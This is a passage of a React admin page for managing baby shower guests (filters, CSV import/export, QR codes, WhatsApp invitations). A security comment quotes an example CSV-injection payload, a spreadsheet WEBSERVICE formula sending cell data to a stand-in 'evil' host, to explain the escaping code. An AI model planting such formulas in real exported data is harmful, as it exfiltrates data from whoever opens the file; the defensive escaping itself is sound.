import { useEffect, useState, useRef, useCallback, useMemo } from 'react';
import { createPortal } from 'react-dom';
import { Link } from 'react-router-dom';
import {
  Armchair, FileText, Utensils, GlassWater, Cake, CheckCircle2, PartyPopper,
  Mail, XCircle, ClipboardList, Check, QrCode, Link2, Trash2, Users, Download,
  Pencil, Search, X, ChevronDown, ChevronRight, LayoutList, Layers,
  SortAsc, SortDesc, Filter, MessageCircle, Copy, StickyNote,
} from 'lucide-react';
import { fetchAllGuests, createGuest, importGuestsFromCSV, deleteGuest, updateGuest } from '../../services/guests';
import { fetchDefaultEvent } from '../../services/events';
import { generateQrDataUrl, downloadQrImage, getInvitationUrl, exportQrZip } from '../../lib/qr';
import type { GuestWithRedemptions, Event, Guest } from '../../types';

/**
 * SEC-004: Escape a value for safe CSV output. Cells that begin with
 * `=`, `+`, `-`, `@`, TAB or CR are fed to Excel/Sheets as formulas
 * (CSV Injection / CWE-1236). We prefix a single-quote to neutralize
 * the formula, always wrap in double-quotes, and escape embedded quotes
 * by doubling them per RFC 4180.
 */
function csvCell(raw: unknown): string {
  const s = String(raw ?? '');
  const needsFormulaEscape = /^[=+\-@\t\r]/.test(s);
  const safe = needsFormulaEscape ? `'${s}` : s;
  return `"${safe.replace(/"/g, '""')}"`;
}

type StatusFilter = 'all' | 'invited' | 'confirmed' | 'declined' | 'attended' | 'no_seat' | 'with_seat';
type SortBy = 'name' | 'seat';
type ViewMode = 'list' | 'groups';

async function copyToClipboard(text: string): Promise<void> {
  try {
    await navigator.clipboard.writeText(text);
  } catch {
    const el = document.createElement('textarea');
    el.value = text;
    el.style.position = 'fixed';
    el.style.opacity = '0';
    document.body.appendChild(el);
    el.focus();
    el.select();
    document.execCommand('copy');
    document.body.removeChild(el);
  }
}

const statusMeta: Record<string, { label: string; color: string; dot: string; bg: string }> = {
  invited:   { label: 'Pendiente',   color: 'text-blue-400',   dot: 'bg-blue-400',   bg: 'bg-blue-500/10 text-blue-300 border-blue-500/20' },
  confirmed: { label: 'Confirmado',  color: 'text-green-400',  dot: 'bg-green-400',  bg: 'bg-green-500/10 text-green-300 border-green-500/20' },
  declined:  { label: 'Declinó',     color: 'text-red-400',    dot: 'bg-red-400',    bg: 'bg-red-500/10 text-red-300 border-red-500/20' },
  attended:  { label: 'Asistió',     color: 'text-purple-400', dot: 'bg-purple-400', bg: 'bg-purple-500/10 text-purple-300 border-purple-500/20' },
};

function redemptionOf(g: GuestWithRedemptions, type: string) {
  return g.redemptions?.find(r => r.type === type);
}

function formatTs(ts: string | null): string {
  if (!ts) return '—';
  return new Date(ts).toLocaleString('es-GT', { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit', hour12: true });
}

export default function Guests() {
  const [guests, setGuests] = useState<GuestWithRedemptions[]>([]);
  const [event, setEvent] = useState<Event | null>(null);
  const [loading, setLoading] = useState(true);
  const [search, setSearch] = useState('');
  const [statusFilter, setStatusFilter] = useState<StatusFilter>('all');
  const [groupFilter, setGroupFilter] = useState<string>('');
  const [showAdd, setShowAdd] = useState(false);
  const [showImport, setShowImport] = useState(false);
  const [showFilters, setShowFilters] = useState(false);
  const [toast, setToast] = useState<{ msg: string; ok: boolean } | null>(null);
  const [selectedGuest, setSelectedGuest] = useState<GuestWithRedemptions | null>(null);
  const [qrPreview, setQrPreview] = useState<{ name: string; dataUrl: string; token: string } | null>(null);
  const [deleteConfirm, setDeleteConfirm] = useState<string | null>(null);
  const [sortBy, setSortBy] = useState<SortBy>('name');
  const [sortAsc, setSortAsc] = useState(true);
  const [viewMode, setViewMode] = useState<ViewMode>('list');
  const [collapsedGroups, setCollapsedGroups] = useState<Set<string>>(new Set());
  const [showWhatsApp, setShowWhatsApp] = useState(false);
  const [waTarget, setWaTarget] = useState<'invited' | 'all'>('invited');
  const [waCopied, setWaCopied] = useState(false);
  const [duplicateLoading, setDuplicateLoading] = useState(false);
  const [editNotes, setEditNotes] = useState('');
  const [savingNotes, setSavingNotes] = useState(false);
  const [exportingZip, setExportingZip] = useState(false);
  const [zipProgress, setZipProgress] = useState(0);
  const [editMode, setEditMode] = useState(false);
  const [editName, setEditName] = useState('');
  const [editPhone, setEditPhone] = useState('');
  const [editGroup, setEditGroup] = useState('');
  const [editPlusOnes, setEditPlusOnes] = useState(0);
  const [editSeat, setEditSeat] = useState('');
  const [editFoodQ, setEditFoodQ] = useState(1);
  const [editDrinkQ, setEditDrinkQ] = useState(2);
  const [editCakeQ, setEditCakeQ] = useState(1);
  const [editLoading, setEditLoading] = useState(false);
  const [editIsGodparent, setEditIsGodparent] = useState(false);
  const [editGodparentPhoto, setEditGodparentPhoto] = useState('');
  const [godparentPhotoPreview, setGodparentPhotoPreview] = useState('');
  const fileRef = useRef<HTMLInputElement>(null);
  const godparentPhotoRef = useRef<HTMLInputElement>(null);
  const searchRef = useRef<HTMLInputElement>(null);

  // Add form
  const [newName, setNewName] = useState('');
  const [newPhone, setNewPhone] = useState('');
  const [newGroup, setNewGroup] = useState('');
  const [newPlusOnes, setNewPlusOnes] = useState(0);
  const [newSeat, setNewSeat] = useState('');
  const [newFoodQ, setNewFoodQ] = useState(1);
  const [newDrinkQ, setNewDrinkQ] = useState(2);
  const [newCakeQ, setNewCakeQ] = useState(1);
  const [addLoading, setAddLoading] = useState(false);

  const notify = useCallback((msg: string, ok = true) => {
    setToast({ msg, ok });
    setTimeout(() => setToast(null), 3000);
  }, []);

  const load = useCallback(async () => {
    try {
      const ev = await fetchDefaultEvent();
      setEvent(ev);
      setGuests(await fetchAllGuests(ev.id));
    } catch (err) {
      if (import.meta.env.DEV) console.error(err);
    } finally {
      setLoading(false);
    }
  }, []);

  useEffect(() => { load(); }, [load]);

  useEffect(() => {
    if (selectedGuest) setEditNotes(selectedGuest.notes || '');
  // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [selectedGuest?.id]);

  useEffect(() => {
    const total = newPlusOnes + 1;
    setNewFoodQ(total * (event?.food_per_person ?? 1));
    setNewDrinkQ(total * (event?.drink_per_person ?? 2));
    setNewCakeQ(total * (event?.cake_per_person ?? 1));
  }, [newPlusOnes, event]);

  // All unique groups sorted alphabetically
  const allGroups = useMemo(() => {
    const s = new Set<string>();
    guests.forEach(g => { if (g.group_name) s.add(g.group_name); });
    return Array.from(s).sort((a, b) => a.localeCompare(b, 'es'));
  }, [guests]);

  async function handleAdd(e: React.FormEvent) {
    e.preventDefault();
    if (!event) return;
    setAddLoading(true);
    try {
      await createGuest({
        event_id: event.id, name: newName,
        phone: newPhone || undefined, group_name: newGroup || undefined,
        plus_ones: newPlusOnes, seat_number: newSeat || undefined,
        food_quota: newFoodQ, drink_quota: newDrinkQ, cake_quota: newCakeQ,
      });
      setNewName(''); setNewPhone(''); setNewGroup(''); setNewPlusOnes(0); setNewSeat('');
      setShowAdd(false);
      notify(`✅ ${newName} agregado`);
      await load();
    } catch {
      notify('Error al agregar invitado', false);
    } finally {
      setAddLoading(false);
    }
  }

  async function handleCSV(e: React.ChangeEvent<HTMLInputElement>) {
    const file = e.target.files?.[0];
    if (!file || !event) return;
    try {
      const text = await file.text();
      const imported = await importGuestsFromCSV(text, event.id);
      await load();
      setShowImport(false);
      notify(`✅ ${imported.length} invitados importados`);
    } catch {
      notify('Error al importar CSV', false);
    }
  }

  async function handleDelete(id: string) {
    try {
      await deleteGuest(id);
      setDeleteConfirm(null);
      setSelectedGuest(null);
      notify('Invitado eliminado');
      await load();
    } catch {
      notify('Error al eliminar', false);
    }
  }

  function exportCSV() {
    // SEC-004: every cell passes through csvCell() so a guest name like
    // `=WEBSERVICE("http://evil/?x=" & A1)` can't exfiltrate data when
    // the CSV is opened in Excel or Sheets.
    const header = ['Nombre','Teléfono','Grupo','Acompañantes','Silla','Comida','Bebida','Pastel','Estado','RSVP']
      .map(csvCell).join(',') + '\n';
    const rows = guests.map(g => [
      csvCell(g.name),
      csvCell(g.phone || ''),
      csvCell(g.group_name || ''),
      csvCell(g.plus_ones),
      csvCell(g.seat_number || ''),
      csvCell(g.food_quota),
      csvCell(g.drink_quota),
      csvCell(g.cake_quota),
      csvCell(g.status),
      csvCell(g.rsvp_confirmed ? 'Sí' : (g.rsvp_confirmed_at ? 'No' : 'Pendiente')),
    ].join(',')).join('\n');
    const blob = new Blob(['\ufeff' + header + rows], { type: 'text/csv;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    try {
      const a = document.createElement('a');
      a.href = url; a.download = 'invitados.csv'; a.click();
    } finally {
      URL.revokeObjectURL(url);
    }
  }

  function openWhatsApp(g: GuestWithRedemptions) {
    const url = getInvitationUrl(g.token);
    const phone = g.phone?.replace(/\D/g, '');
    const msg = encodeURIComponent(`Hola ${g.name.split(' ')[0]}! 🎀 Aquí está tu invitación digital para el Baby Shower:\n${url}`);
    const waUrl = phone
      ? `https://wa.me/${phone}?text=${msg}`
      : `https://wa.me/?text=${msg}`;
    window.open(waUrl, '_blank');
  }

  async function handleExportZip() {
    if (exportingZip) return;
    const targets = statusFilter === 'all' ? guests : filtered;
    setExportingZip(true);
    setZipProgress(0);
    try {
      await exportQrZip(targets, (done, total) => setZipProgress(Math.round((done / total) * 100)));
      notify(`✅ ${targets.length} QRs exportados`);
    } catch {
      notify('Error al exportar QRs', false);
    } finally {
      setExportingZip(false);
      setZipProgress(0);
    }
  }

  async function handleSaveNotes(guestId: string, notes: string) {
    setSavingNotes(true);
    try {
      await updateGuest(guestId, { notes: notes || null });
      setGuests(prev => prev.map(g => g.id === guestId ? { ...g, notes: notes || null } : g));
      if (selectedGuest?.id === guestId) setSelectedGuest(prev => prev ? { ...prev, notes: notes || null } : prev);
      notify('✅ Nota guardada');
    } catch {
      notify('Error al guardar nota', false);
    } finally {
      setSavingNotes(false);
    }
  }

  async function handleDuplicate(g: GuestWithRedemptions) {
    if (!event || duplicateLoading) return;
    setDuplicateLoading(true);
    try {
      await createGuest({
        event_id: event.id,
        name: `${g.name} (copia)`,
        phone: g.phone || undefined,
        group_name: g.group_name || undefined,
        plus_ones: g.plus_ones,
        food_quota: g.food_quota,
        drink_quota: g.drink_quota,
        cake_quota: g.cake_quota,
      });
      await load();
      setSelectedGuest(null);
      notify(`✅ ${g.name} duplicado`);
    } catch {
      notify('Error al duplicar', false);
    } finally {
      setDuplicateLoading(false);
    }
  }

  function startEdit(g: GuestWithRedemptions) {
    setEditName(g.name);
    setEditPhone(g.phone || '');
    setEditGroup(g.group_name || '');
    setEditPlusOnes(g.plus_ones);
    setEditSeat(g.seat_number || '');
    setEditFoodQ(g.food_quota);
    setEditDrinkQ(g.drink_quota);
    setEditCakeQ(g.cake_quota);
    setEditIsGodparent(g.is_godparent || false);
    setEditGodparentPhoto(g.godparent_photo_url || '');
    setGodparentPhotoPreview(g.godparent_photo_url || '');
    setEditMode(true);
  }

  async function handleEditSave() {
    if (!selectedGuest) return;
    setEditLoading(true);
    try {
      await updateGuest(selectedGuest.id, {
        name: editName,
        phone: editPhone || null,
        group_name: editGroup || null,
        plus_ones: editPlusOnes,
        seat_number: editSeat.trim() || null,
        food_quota: editFoodQ,
        drink_quota: editDrinkQ,
        cake_quota: editCakeQ,
        is_godparent: editIsGodparent,
        godparent_photo_url: editGodparentPhoto || null,
      });
      const updated = { ...selectedGuest, name: editName, phone: editPhone || null, group_name: editGroup || null, plus_ones: editPlusOnes, seat_number: editSeat.trim() || null, food_quota: editFoodQ, drink_quota: editDrinkQ, cake_quota: editCakeQ, is_godparent: editIsGodparent, godparent_photo_url: editGodparentPhoto || null };
      setSelectedGuest(updated);
      setGuests(prev => prev.map(g => g.id === updated.id ? updated : g));
      setEditMode(false);
      notify(`✅ ${editName} actualizado`);
    } catch {
      notify('Error al guardar cambios', false);
    } finally {
      setEditLoading(false);
    }
  }

  async function handleStatusChange(status: Guest['status']) {
    if (!selectedGuest) return;
    try {
      await updateGuest(selectedGuest.id, { status });
      const updated = { ...selectedGuest, status };
      setSelectedGuest(updated);
      setGuests(prev => prev.map(g => g.id === selectedGuest.id ? updated : g));
      notify(`Estado: ${statusMeta[status]?.label}`);
    } catch {
      notify('Error al cambiar estado', false);
    }
  }

  async function handleSeatChange(guestId: string, newSeat: string) {
    setGuests(prev => prev.map(g => g.id === guestId ? { ...g, seat_number: newSeat || null } : g));
    try {
      await updateGuest(guestId, { seat_number: newSeat || null });
    } catch {
      notify('Error al guardar silla', false);
      await load();
    }
  }

  async function showQr(g: GuestWithRedemptions) {
    const dataUrl = await generateQrDataUrl(g.token);
    setSelectedGuest(null);
    setQrPreview({ name: g.name, dataUrl, token: g.token });
  }

  function toggleGroup(group: string) {
    setCollapsedGroups(prev => {
      const next = new Set(prev);
      if (next.has(group)) next.delete(group);
      else next.add(group);
      return next;
    });
  }

  const filtered = useMemo(() => {
    const q = search.toLowerCase();
    const base = guests.filter(g => {
      const matchSearch = !q || g.name.toLowerCase().includes(q)
        || (g.group_name?.toLowerCase() ?? '').includes(q)
        || (g.seat_number?.toLowerCase() ?? '').includes(q);
      const matchGroup = !groupFilter || g.group_name === groupFilter;
      if (statusFilter === 'no_seat')   return matchSearch && matchGroup && !g.seat_number;
      if (statusFilter === 'with_seat') return matchSearch && matchGroup && !!g.seat_number;
      const matchStatus = statusFilter === 'all' || g.status === statusFilter;
      return matchSearch && matchGroup && matchStatus;
    });

    return [...base].sort((a, b) => {
      let cmp = 0;
      if (sortBy === 'seat') {
        const na = a.seat_number ? parseInt(a.seat_number) || 0 : Infinity;
        const nb = b.seat_number ? parseInt(b.seat_number) || 0 : Infinity;
        cmp = na - nb;
      } else {
        cmp = a.name.localeCompare(b.name, 'es');
      }
      return sortAsc ? cmp : -cmp;
    });
  }, [guests, search, statusFilter, groupFilter, sortBy, sortAsc]);

  // Group view: group guests by group_name, sorted alphabetically
  const groupedGuests = useMemo(() => {
    const map = new Map<string, GuestWithRedemptions[]>();
    filtered.forEach(g => {
      const key = g.group_name || '(Sin grupo)';
      if (!map.has(key)) map.set(key, []);
      map.get(key)!.push(g);
    });
    return Array.from(map.entries()).sort(([a], [b]) => {
      if (a === '(Sin grupo)') return 1;
      if (b === '(Sin grupo)') return -1;
      return a.localeCompare(b, 'es');
    });
  }, [filtered]);

  // Count real people (guest + plus_ones) per status
  const personas = (list: GuestWithRedemptions[]) => list.reduce((s, g) => s + 1 + g.plus_ones, 0);
  const counts: Record<StatusFilter, number> = {
    all:       personas(guests),
    invited:   personas(guests.filter(g => g.status === 'invited')),
    confirmed: personas(guests.filter(g => g.status === 'confirmed')),
    declined:  personas(guests.filter(g => g.status === 'declined')),
    attended:  personas(guests.filter(g => g.status === 'attended')),
    no_seat:   guests.filter(g => !g.seat_number).length,
    with_seat: guests.filter(g => !!g.seat_number).length,
  };

  const activeFiltersCount = [
    statusFilter !== 'all' ? 1 : 0,
    groupFilter ? 1 : 0,
  ].reduce((a, b) => a + b, 0);

  if (loading) return (
    <div className="flex items-center justify-center h-64">
      <div className="animate-pulse-soft text-white/50 text-sm">Cargando...</div>
    </div>
  );

  return (
    <div className="animate-fade-in space-y-4">
      {/* Toast */}
      {toast && (
        <div className={`fixed left-4 right-4 z-50 max-w-sm mx-auto px-4 py-3 rounded-2xl shadow-xl
                         text-white text-sm font-medium text-center animate-slide-up
                         ${toast.ok ? 'bg-green-600/90' : 'bg-red-500/90'}`}
          style={{ bottom: 'calc(80px + env(safe-area-inset-bottom, 0px))' }}>
          {toast.msg}
        </div>
      )}

      {/* Header */}
      <div className="flex items-center justify-between gap-2">
        <div className="min-w-0">
          <h1 className="text-xl font-bold text-white leading-tight">Invitados</h1>
          <p className="text-white/40 text-xs mt-0.5">
            {counts.all} personas · {guests.length} invitaciones · {counts.confirmed} confirm.
          </p>
        </div>
        <div className="flex gap-1.5 flex-none items-center">
          {/* Secondary actions — icon-only compact row */}
          <div className="flex gap-1">
            <Link to="/admin/seats"
              className="p-2 rounded-xl bg-indigo-500/20 border border-indigo-500/30 text-indigo-300
                         transition-all hover:bg-indigo-500/30 flex items-center"
              title="Gestionar sillas">
              <Armchair size={15} />
            </Link>
            <button onClick={() => setShowWhatsApp(!showWhatsApp)}
              className={`p-2 rounded-xl border transition-all
                ${showWhatsApp ? 'bg-green-500/20 border-green-500/30 text-green-400' : 'bg-white/5 border-white/10 text-white/50 hover:bg-white/10'}`}
              title="WhatsApp masivo">
              <MessageCircle size={15} />
            </button>
            <button onClick={exportCSV}
              className="p-2 rounded-xl bg-white/5 border border-white/10 text-white/50 hover:bg-white/10 transition-all"
              title="Exportar CSV">
              <Download size={15} />
            </button>
            <button onClick={handleExportZip} disabled={exportingZip}
              className="p-2 rounded-xl bg-white/5 border border-white/10 text-white/50 hover:bg-white/10 transition-all disabled:opacity-40"
              title="Exportar QRs como ZIP">
              {exportingZip ? <span className="text-[10px] font-bold text-admin-accent w-[15px] text-center">{zipProgress}%</span> : <QrCode size={15} />}
            </button>
            <button onClick={() => setShowImport(!showImport)}
              className="p-2 rounded-xl bg-white/5 border border-white/10 text-white/50 hover:bg-white/10 transition-all"
              title="Importar CSV">
              <FileText size={15} />
            </button>
          </div>
          <button onClick={() => { setShowAdd(!showAdd); setShowImport(false); }}
            className="h-9 px-3 rounded-xl bg-admin-accent/80 hover:bg-admin-accent text-white text-xs font-semibold shadow transition-all whitespace-nowrap">
            + Añadir
          </button>
        </div>
      </div>

      {/* WhatsApp masivo panel */}
      {showWhatsApp && (() => {
        const targets = guests.filter(g =>
          waTarget === 'invited' ? g.status === 'invited' : true
        );
        const withPhone = targets.filter(g => g.phone);
        const withoutPhone = targets.filter(g => !g.phone);
        return (
          <div className="glass-dark rounded-2xl p-4 space-y-3 animate-slide-up">
            <div className="flex items-center justify-between">
              <p className="text-white font-semibold text-sm flex items-center gap-2">
                <MessageCircle size={15} className="text-green-400" /> Envío por WhatsApp
              </p>
              <button onClick={() => setShowWhatsApp(false)} className="text-white/30 hover:text-white/60 transition-colors">
                <X size={15} />
              </button>
            </div>
            {/* Target selector */}
            <div className="flex gap-2">
              {([
                { key: 'invited', label: `Pendientes (${guests.filter(g => g.status === 'invited').length})` },
                { key: 'all',     label: `Todos (${guests.length})` },
              ] as const).map(t => (
                <button key={t.key} onClick={() => setWaTarget(t.key)}
                  className={`flex-1 py-2 rounded-xl text-xs font-semibold border transition-all
                    ${waTarget === t.key ? 'bg-green-500/20 text-green-300 border-green-500/30' : 'bg-white/5 text-white/40 border-white/10 hover:bg-white/10'}`}>
                  {t.label}
                </button>
              ))}
            </div>
            <div className="flex items-center gap-3 text-xs text-white/40 px-1">
              <span className="text-green-400 font-semibold">{withPhone.length} con teléfono</span>
              {withoutPhone.length > 0 && <span className="text-orange-400">{withoutPhone.length} sin teléfono (link genérico)</span>}
            </div>
            <div className="grid grid-cols-2 gap-2">
              {/* Enviar uno por uno */}
              <button
                onClick={() => {
                  targets.forEach((g, i) => setTimeout(() => openWhatsApp(g), i * 400));
                }}
                className="min-h-[44px] py-2.5 rounded-xl bg-green-500/20 border border-green-500/30 text-green-300
                           text-sm font-semibold hover:bg-green-500/30 transition-all flex items-center justify-center gap-1.5">
                <MessageCircle size={14} /> Abrir todos ({targets.length})
              </button>
              {/* Copiar todos los links */}
              <button
                onClick={async () => {
                  const text = targets.map(g => `${g.name}: ${getInvitationUrl(g.token)}`).join('\n');
                  await copyToClipboard(text);
                  setWaCopied(true);
                  setTimeout(() => setWaCopied(false), 2000);
                }}
                className="min-h-[44px] py-2.5 rounded-xl bg-white/5 border border-white/10 text-white/60
                           text-sm font-semibold hover:bg-white/10 transition-all flex items-center justify-center gap-1.5">
                {waCopied ? <Check size={14} /> : <Copy size={14} />}
                {waCopied ? 'Copiado!' : 'Copiar links'}
              </button>
            </div>
            <p className="text-white/40 text-xs text-center">
              "Abrir todos" abre una pestaña de WhatsApp por invitado con su link personalizado
            </p>
          </div>
        );
      })()}

      {/* Quick stats strip */}
      <div className="grid grid-cols-2 gap-2">
        {([
          { key: 'invited'   as const, label: 'Pendientes',  count: counts.invited,   color: 'text-blue-300',   bg: 'bg-blue-500/10' },
          { key: 'confirmed' as const, label: 'Confirmados', count: counts.confirmed,  color: 'text-green-300',  bg: 'bg-green-500/10' },
          { key: 'declined'  as const, label: 'Declinaron',  count: counts.declined,   color: 'text-red-300',    bg: 'bg-red-500/10' },
          { key: 'attended'  as const, label: 'Asistieron',  count: counts.attended,   color: 'text-purple-300', bg: 'bg-purple-500/10' },
        ]).map(s => (
          <button key={s.label}
            onClick={() => setStatusFilter(prev => prev === s.key ? 'all' : s.key)}
            className={`${s.bg} rounded-xl px-3 py-2.5 flex items-center gap-3 transition-all hover:opacity-80 active:scale-95
              ${statusFilter === s.key ? 'ring-1 ring-white/20' : ''}`}>
            <p className={`text-2xl font-bold ${s.color} flex-none`}>{s.count}</p>
            <p className="text-white/50 text-xs leading-tight text-left">{s.label}</p>
          </button>
        ))}
      </div>

      {/* Import CSV */}
      {showImport && (
        <div className="glass-dark rounded-2xl p-4 animate-slide-up">
          <p className="text-white text-sm font-semibold mb-1">Importar CSV</p>
          <p className="text-white/40 text-xs mb-3">
            Columnas: <code className="bg-white/10 px-1.5 py-0.5 rounded text-[11px]">name, phone, group_name, plus_ones, seat, food_quota, drink_quota, cake_quota</code>
          </p>
          <input ref={fileRef} type="file" accept=".csv" onChange={handleCSV}
            className="w-full text-xs text-white/50 file:mr-3 file:py-2 file:px-3 file:rounded-xl
                       file:border-0 file:bg-admin-accent/20 file:text-admin-accent file:font-semibold
                       file:text-xs hover:file:bg-admin-accent/30 file:cursor-pointer" />
        </div>
      )}

      {/* Add form */}
      {showAdd && (
        <form onSubmit={handleAdd} className="glass-dark rounded-2xl p-4 space-y-3 animate-slide-up">
          <div className="flex items-center justify-between">
            <p className="text-white text-sm font-semibold">Agregar invitado</p>
            <button type="button" onClick={() => setShowAdd(false)} className="text-white/30 hover:text-white/60 transition-colors">
              <X size={16} />
            </button>
          </div>
          <div className="grid grid-cols-2 gap-2">
            <input type="text" placeholder="Nombre *" value={newName} required
              onChange={e => setNewName(e.target.value)}
              className="px-3 py-2.5 rounded-xl bg-white/5 border border-white/10 text-white text-sm placeholder-white/30 focus:outline-none focus:border-admin-accent/40 col-span-2" />
            <input type="tel" placeholder="Teléfono" value={newPhone}
              onChange={e => setNewPhone(e.target.value)}
              className="px-3 py-2.5 rounded-xl bg-white/5 border border-white/10 text-white text-sm placeholder-white/30 focus:outline-none focus:border-admin-accent/40" />
            <input type="text" placeholder="Grupo" value={newGroup}
              onChange={e => setNewGroup(e.target.value)}
              list="group-suggestions"
              className="px-3 py-2.5 rounded-xl bg-white/5 border border-white/10 text-white text-sm placeholder-white/30 focus:outline-none focus:border-admin-accent/40" />
            <datalist id="group-suggestions">
              {allGroups.map(g => <option key={g} value={g} />)}
            </datalist>
            <input type="text" placeholder="# Silla" value={newSeat}
              onChange={e => setNewSeat(e.target.value)}
              className="px-3 py-2.5 rounded-xl bg-white/5 border border-white/10 text-white text-sm placeholder-white/30 focus:outline-none focus:border-admin-accent/40" />
            <div className="flex items-center gap-2 px-3 py-2.5 rounded-xl bg-white/5 border border-white/10 col-span-2">
              <span className="text-white/40 text-xs flex-1">Acompañantes:</span>
              <button type="button" onClick={() => setNewPlusOnes(Math.max(0, newPlusOnes - 1))}
                className="w-9 h-9 rounded-xl bg-white/10 text-white text-base flex items-center justify-center active:bg-white/20">−</button>
              <span className="text-white text-sm w-6 text-center font-semibold">{newPlusOnes}</span>
              <button type="button" onClick={() => setNewPlusOnes(newPlusOnes + 1)}
                className="w-9 h-9 rounded-xl bg-white/10 text-white text-base flex items-center justify-center active:bg-white/20">+</button>
            </div>
          </div>
          <div className="space-y-2">
            {[
              { Icon: Utensils,   label: 'Comida', val: newFoodQ, set: setNewFoodQ },
              { Icon: GlassWater, label: 'Bebida', val: newDrinkQ, set: setNewDrinkQ },
              { Icon: Cake,       label: 'Pastel', val: newCakeQ, set: setNewCakeQ },
            ].map(q => (
              <div key={q.label} className="flex items-center gap-3 px-3 py-2.5 rounded-xl bg-white/5 border border-white/10">
                <q.Icon size={14} className="text-white/40 flex-none" />
                <span className="text-white/60 text-sm flex-1">{q.label}</span>
                <div className="flex items-center gap-2">
                  <button type="button" onClick={() => q.set(Math.max(0, q.val - 1))}
                    className="w-9 h-9 rounded-xl bg-white/10 text-white text-base flex items-center justify-center active:bg-white/20">−</button>
                  <span className="text-white text-sm w-6 text-center font-semibold">{q.val}</span>
                  <button type="button" onClick={() => q.set(q.val + 1)}
                    className="w-9 h-9 rounded-xl bg-white/10 text-white text-base flex items-center justify-center active:bg-white/20">+</button>
                </div>
              </div>
            ))}
          </div>
          <div className="flex gap-2">
            <button type="submit" disabled={addLoading}
              className="flex-1 py-3 rounded-xl bg-admin-accent text-white text-sm font-semibold disabled:opacity-50 transition-all">
              {addLoading ? 'Guardando...' : 'Guardar'}
            </button>
            <button type="button" onClick={() => setShowAdd(false)}
              className="px-4 py-3 rounded-xl bg-white/5 border border-white/10 text-white/50 text-sm">
              Cancelar
            </button>
          </div>
        </form>
      )}

      {/* Search + toolbar */}
      <div className="space-y-2">
        <div className="flex gap-2">
          <div className="relative flex-1">
            <Search size={15} className="absolute left-3 top-1/2 -translate-y-1/2 text-white/30 pointer-events-none" />
            <input
              ref={searchRef}
              type="text"
              placeholder="Buscar nombre, grupo o silla..."
              value={search}
              onChange={e => setSearch(e.target.value)}
              className="w-full pl-9 pr-9 py-2.5 rounded-xl bg-white/5 border border-white/10 text-white
                         placeholder-white/30 focus:outline-none focus:border-admin-accent/40 text-sm"
            />
            {search && (
              <button onClick={() => { setSearch(''); searchRef.current?.focus(); }}
                className="absolute right-3 top-1/2 -translate-y-1/2 text-white/30 hover:text-white/60 transition-colors">
                <X size={14} />
              </button>
            )}
          </div>

          {/* Filter toggle */}
          <button
            onClick={() => setShowFilters(!showFilters)}
            className={`relative px-3 py-2.5 rounded-xl border text-xs font-semibold transition-all flex items-center gap-1.5
              ${showFilters || activeFiltersCount > 0
                ? 'bg-admin-accent/20 border-admin-accent/30 text-admin-accent'
                : 'bg-white/5 border-white/10 text-white/50 hover:bg-white/10'}`}>
            <Filter size={13} />
            {activeFiltersCount > 0 && (
              <span className="absolute -top-1.5 -right-1.5 w-4 h-4 rounded-full bg-admin-accent text-white text-[9px] flex items-center justify-center font-bold">
                {activeFiltersCount}
              </span>
            )}
          </button>

          {/* Sort */}
          <button
            onClick={() => {
              if (sortBy === 'name') { setSortAsc(prev => !prev); }
              else { setSortBy('name'); setSortAsc(true); }
            }}
            onContextMenu={e => { e.preventDefault(); setSortBy(s => s === 'name' ? 'seat' : 'name'); setSortAsc(true); }}
            className={`px-3 py-2.5 rounded-xl border text-xs font-semibold transition-all flex items-center gap-1.5
              ${sortBy === 'seat'
                ? 'bg-indigo-500/20 border-indigo-500/30 text-indigo-300'
                : 'bg-white/5 border-white/10 text-white/50 hover:bg-white/10'}`}
            title="Clic: cambiar dirección · Clic derecho: cambiar campo">
            {sortAsc ? <SortAsc size={13} /> : <SortDesc size={13} />}
            <span>{sortBy === 'seat' ? 'Silla' : 'A-Z'}</span>
          </button>

          {/* View mode */}
          <button
            onClick={() => setViewMode(v => v === 'list' ? 'groups' : 'list')}
            className={`p-2.5 rounded-xl border text-xs transition-all
              ${viewMode === 'groups'
                ? 'bg-amber-500/20 border-amber-500/30 text-amber-300'
                : 'bg-white/5 border-white/10 text-white/50 hover:bg-white/10'}`}
            title={viewMode === 'groups' ? 'Vista lista' : 'Vista por grupos'}>
            {viewMode === 'groups' ? <Layers size={14} /> : <LayoutList size={14} />}
          </button>
        </div>

        {/* Expanded filters */}
        {showFilters && (
          <div className="glass-dark rounded-2xl p-3 space-y-2.5 animate-slide-up">
            {/* Status pills */}
            <div>
              <p className="text-white/40 text-[10px] uppercase tracking-wider font-semibold mb-1.5">Estado</p>
              <div className="flex gap-1.5 flex-wrap">
                {([
                  { key: 'all' as StatusFilter,       label: 'Todos' },
                  { key: 'confirmed' as StatusFilter, label: 'Confirmados' },
                  { key: 'attended' as StatusFilter,  label: 'Asistieron' },
                  { key: 'invited' as StatusFilter,   label: 'Pendientes' },
                  { key: 'declined' as StatusFilter,  label: 'Declinaron' },
                  { key: 'no_seat' as StatusFilter,   label: 'Sin silla' },
                  { key: 'with_seat' as StatusFilter, label: 'Con silla' },
                ]).map(f => (
                  <button key={f.key} onClick={() => setStatusFilter(f.key)}
                    className={`px-3 py-2 rounded-lg text-xs font-semibold border transition-all min-h-[36px] active:scale-95
                      ${statusFilter === f.key
                        ? 'bg-admin-accent/20 text-admin-accent border-admin-accent/30'
                        : 'bg-white/5 text-white/40 border-white/10 hover:bg-white/10'}`}>
                    {f.label} <span className="opacity-60">({counts[f.key]})</span>
                  </button>
                ))}
              </div>
            </div>

            {/* Group filter */}
            {allGroups.length > 0 && (
              <div>
                <p className="text-white/40 text-[10px] uppercase tracking-wider font-semibold mb-1.5">Grupo</p>
                <div className="flex gap-1.5 flex-wrap">
                  <button onClick={() => setGroupFilter('')}
                    className={`px-3 py-2 rounded-lg text-xs font-semibold border transition-all min-h-[36px] active:scale-95
                      ${!groupFilter ? 'bg-admin-accent/20 text-admin-accent border-admin-accent/30' : 'bg-white/5 text-white/40 border-white/10 hover:bg-white/10'}`}>
                    Todos
                  </button>
                  {allGroups.map(grp => (
                    <button key={grp} onClick={() => setGroupFilter(groupFilter === grp ? '' : grp)}
                      className={`px-3 py-2 rounded-lg text-xs font-semibold border transition-all min-h-[36px] active:scale-95
                        ${groupFilter === grp ? 'bg-amber-500/20 text-amber-300 border-amber-500/30' : 'bg-white/5 text-white/40 border-white/10 hover:bg-white/10'}`}>
                      {grp}
                    </button>
                  ))}
                </div>
              </div>
            )}

            {/* Sort field */}
            <div>
